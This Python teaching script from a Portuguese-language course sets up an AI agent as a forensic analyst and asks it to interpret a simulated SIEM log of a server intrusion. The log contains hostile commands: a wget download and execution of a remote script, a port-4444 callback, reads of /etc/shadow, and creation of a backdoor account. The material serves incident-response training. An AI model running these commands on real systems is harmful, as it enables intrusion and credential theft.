# exemplos/aula02/thinking.py
# Dia 2 — Modo thinking / reasoning para análise complexa
# Rode a partir da raiz:  uv run python exemplos/aula02/thinking.py
from dotenv import load_dotenv
from agno.agent import Agent
from agno.models.openai import OpenAIChat

load_dotenv()

agente = Agent(
    model=OpenAIChat(id="gpt-5.4"),
    description="Analista forense digital especializado em resposta a incidentes.",
    instructions=[
        "Analise cada evidência individualmente antes de correlacionar",
        "Considere hipóteses alternativas antes de concluir",
        "Indique o nível de confiança: ALTO | MÉDIO | BAIXO",
    ],
    reasoning=True,   # ativa raciocínio passo a passo
    markdown=True,
)

cenario = """
Eventos no SIEM — Servidor prod-01:

03:14 - SSH login bem-sucedido: root de 185.220.101.45 (RU)
03:17 - wget http://185.220.101.45/update.sh -O /tmp/.update
03:18 - chmod +x /tmp/.update && /tmp/.update
03:19 - Conexão TCP de saída: 185.220.101.45:4444 (persistente)
03:21 - Leitura: /etc/shadow, /etc/passwd
03:25 - useradd -m -s /bin/bash svc_monitor
03:28 - Varredura interna: 192.168.10.0/24 porta 22
"""

agente.print_response(
    f"Analise esta sequência de eventos:\n{cenario}\n\n"
    "Determine: qual é a cadeia de ataque? Qual o nível de comprometimento? "
    "Quais ações imediatas tomar?",
    stream=True,
)
